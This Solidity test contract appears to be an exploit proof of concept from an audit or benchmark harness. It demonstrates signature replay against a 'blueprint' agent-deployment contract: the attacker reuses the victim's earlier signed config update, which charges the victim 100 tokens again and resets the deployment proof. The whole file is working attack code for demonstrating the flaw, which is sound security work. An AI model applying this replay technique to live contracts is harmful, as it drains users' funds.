// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L07_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    address constant BOB = address(0xB0B);
    uint256 constant COST = 100e18;

    function exploit() internal override {
        address alice = vm.addr(ALICE_PK);
        _victim(alice);
        _attacker(BOB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayments();
        _fundAlice(alice);

        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 req = _createDeployment(alice, pid);

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, req);

        bytes memory sig1 = _signUpdate(pid, "config-v1");
        _updateWithSig(alice, pid, req, "config-v1", sig1);
        _updateWithSig(alice, pid, req, "config-v2", _signUpdate(pid, "config-v2"));

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, req, "proof-v2");
        assertEq(blueprint.getDeploymentProof(req), "proof-v2");

        uint256 balBefore = mockToken.balanceOf(alice);
        vm.prank(BOB);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, "config-v1", sig1);
        uint256 balAfter = mockToken.balanceOf(alice);
        assertEq(balBefore - balAfter, COST, "replay did not charge victim");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, req, "proof-v1");
        assertEq(blueprint.getDeploymentProof(req), "proof-v1", "replay did not reset status");
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice(address alice) private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment(address alice, bytes32 pid) private returns (bytes32 req) {
        vm.prank(alice);
        req = blueprint.createAgentWithToken(pid, "proposal", address(0), "server", address(mockToken));
    }

    function _signUpdate(bytes32 pid, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function _updateWithSig(address alice, bytes32 pid, bytes32 req, string memory cfg, bytes memory sig) private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, cfg, sig);
    }
}
